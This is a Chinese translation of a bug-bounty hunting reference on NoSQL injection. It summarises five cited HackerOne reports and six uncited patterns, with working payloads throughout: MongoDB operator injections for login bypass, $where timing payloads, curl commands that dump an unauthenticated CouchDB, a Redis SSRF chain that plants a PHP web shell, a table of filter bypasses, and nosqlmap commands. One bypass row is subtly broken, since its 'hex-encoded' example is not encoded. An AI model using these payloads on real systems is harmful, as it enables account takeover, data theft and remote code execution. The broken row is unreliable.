> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-nosqli.md](../../disclosed-reports/hunt-nosqli.md)

# 已公开披露报告：NoSQL 注入

基于公开漏洞赏金报告构建的模式库。**下文引用的 5 个**是可点击、经内容核实的；其余模式是来自公开披露的操作者知识。该技能的 `report_count` 此前在没有支撑语料库的情况下被断言，现按本目录 README 中的约定，与实际引用的内容（5）核对一致。

---

## 引用的公开示例

### 策略/认证方法中的预认证操作符注入 → 账户接管 → RCE

- **来源：** 一个未认证的 `getPasswordPolicy` 方法未校验其输入，允许 NoSQL 注入泄露密码重置令牌；接管管理员账户进而导致远程代码执行（<https://hackerone.com/reports/1130721>）。
- **模式形态：** 看似无害的方法（策略查询、功能开关读取、设置获取）将 JSON/对象参数直接传入 Mongo 查询。没有认证闸门，因此注入可被匿名触达，而泄露的字段（重置令牌）将其升级为接管。
- **关键技巧：** 在每个未认证方法上（而不只是登录表单）发送对象而非 API 期望的字符串（`{"$ne": null}`、`{"$gt": ""}`、`{"$regex": "^a"}`）。`$regex` 形式会把任何被反射的字段变成盲注预言机。
- **为何重要：** 认证绕过加令牌泄露是本类别的顶端；RCE 是账户接管的尾部。

### 通过查询参数的后认证注入 → 2FA/重置密钥 → 管理员

- **来源：** `users.list` 端点通过 URL 参数接受原始查询对象；注入泄露了密码重置令牌和 2FA 密钥，管理员接管进而导致 RCE（<https://hackerone.com/reports/1130874>）。
- **模式形态：** 端点将用户提供的查询结构传入数据库层。已认证访问并非缓解措施：注入会触达其他用户的记录，包括保护其账户的字段。
- **关键技巧：** 寻找接受查询/过滤/排序对象的端点（`?query=`、`?filter=`、`?sort=`），然后向嵌套值注入操作符。
- **为何重要：** 对面向管理员端点的已认证后注入，是中权限账户变成域管理员的方式。

### `$regex` 注入位于令牌参数，串联第二个注入

- **来源：** 一个 livechat `loginByToken` 方法未校验其 `token` 参数，允许 `$regex` 注入；与 `loadHistory` 注入串联后泄露了访客令牌和 livechat 消息（<https://hackerone.com/reports/2580062>）。
- **模式形态：** 令牌/ID 参数被假设为不透明字符串并原样传递。两个注入组合：一个扩大匹配范围，一个读取匹配到的记录。
- **关键技巧：** 对每个“按令牌查找”的方法，发送 `{"$regex": "^<prefix>"}`，观察响应时序和内容，寻找匹配预言机。
- **为何重要：** 消息历史和访客令牌与 PII 相邻；第二个注入才是把布尔预言机变成数据的关键。

### 用操作符对象替换有类型的字符串参数

- **来源：** DDP 方法接受房间/消息 ID 作为原始无类型参数；用 Mongo 操作符对象（`{"$gt": "4"}`）替代字符串 ID，使授权检查解析到攻击者可访问的房间，而数据查询解析到另一个房间（<https://hackerone.com/reports/3852135>）。
- **模式形态：** 类型混淆就是漏洞：授权路径把参数强制转换为字符串，数据路径把对象传给数据库。两者都成功，但作用于不同对象。
- **关键技巧：** 凡接受字符串 ID 的地方，发送操作符对象，比较授权层和数据层分别如何处理它。
- **为何重要：** 一次干净的跨租户读取，在 HTTP 层从不像是注入。

### 盲注作为时序预言机/DoS

- **来源：** 一个未认证的 `listEmojiCustom` 方法接受可注入参数，产生可测量的服务器延迟（<https://hackerone.com/reports/1757676>）。
- **模式形态：** 不返回任何数据，但注入的操作符改变查询开销，因此响应时间成为信号；足够大的延迟就是拒绝服务。
- **关键技巧：** 使用 `$where`/重正则 payload 并对照基线测量延迟；保持最小化，绝不对实时目标运行持续负载测试。
- **为何重要：** 单独为低严重性，但它确认注入存在，以便后续用带数据的方法跟进。

## 模式 1：通过操作符注入的 MongoDB 认证绕过（Critical，$5,000）

**项目：** 私有（HackerOne）
**端点：** `POST /api/v1/auth/login`
**技术栈：** Node.js + Express + Mongoose

**易受影响的请求：**

```http
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

**响应：** 200 OK + 集合中第一个用户（管理员）的 JWT 令牌

**根因：** `User.findOne({username: req.body.username, password: req.body.password})` 未进行输入清理。

**影响：** 无凭据以管理员身份登录，完全账户接管。

---

## 模式 2：通过 URL 参数的 NoSQLi（High，$2,000）

**端点：** `GET /api/users?role=admin`
**注入：** `GET /api/users?role[$ne]=user`

**效果：** 返回角色不是 "user" 的所有用户：包括管理员和所有其他角色。

**形成的 Mongo 查询：** `{ role: { $ne: "user" } }`

---

## 模式 3：$where JavaScript 注入 → 数据外带（Critical，$10,000）

**技术栈：** 启用了 $where 的 MongoDB（遗留配置）

**基于时间的盲注：**

```json
{"search": {"$where": "function(){ var d=new Date(); while(new Date()-d<5000){}; return true; }"}}
```

**通过时序外带数据：**

```json
{"search": {"$where": "function(){ if(this.email.match(/^admin/)){sleep(3000);} return true; }"}}
```

**影响：** 通过盲注时序信道枚举完整集合数据。

---

## 模式 4：CouchDB 管理 API 暴露（Critical，$8,000）

**端点：** `http://target.com:5984/_all_dbs`
**认证：** 无需认证

**攻击序列：**

```bash
curl http://target.com:5984/_all_dbs
curl http://target.com:5984/users/_all_docs
curl http://target.com:5984/users/DOCUMENT_ID
```

**影响：** 未认证即可完整转储数据库。

---

## 模式 5：正则注入 → 批量密码重置（Medium，$500）

**端点：** `POST /api/forgot-password`
**注入：** `{"email": {"$regex": ".*@company.com$"}}`

**效果：** 为匹配该正则的所有用户触发密码重置。

**影响：** 批量账户枚举 + 通过邮件洪泛的潜在拒绝服务。

---

## 模式 6：Redis SSRF → CONFIG SET → Webshell（Critical，$15,000）

**链：** SSRF → 内部 Redis → CONFIG SET dir /var/www/html → CONFIG SET dbfilename shell.php → BGSAVE

**通过 gopher:// 的命令**

```
gopher://127.0.0.1:6379/_CONFIG SET dir /var/www/html%0d%0a
gopher://127.0.0.1:6379/_CONFIG SET dbfilename shell.php%0d%0a
gopher://127.0.0.1:6379/_SET x "<?php system($_GET[cmd]); ?>"%0d%0a
gopher://127.0.0.1:6379/_BGSAVE%0d%0a
```

**影响：** 从 SSRF + 未认证 Redis 串联得到的完整 RCE。

---

## 绕过表

| 防护                      | 绕过                                          |
| ------------------------- | --------------------------------------------- |
| JSON.parse 拒绝操作符对象 | 使用 URL 参数数组表示法：`password[$ne]=x`    |
| 清理 `$` 前缀             | 十六进制编码：`$gt`                           |
| 对密码做类型检查          | 嵌套：`{"password": {"$gt": "", "$lt": "~"}}` |
| Mongoose 清理插件         | 检查插件是否应用于所有模型                    |

---

## 工具参考

```bash
# nosqlmap auth bypass
nosqlmap -u "https://target.com/api/login" --attack 1 --httpMethod POST \
  --postData '{"username":"INJECT","password":"test"}'

# Manual test
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# URL parameter test
curl "https://target.com/api/users?username[$gt]=&password[$gt]="
```
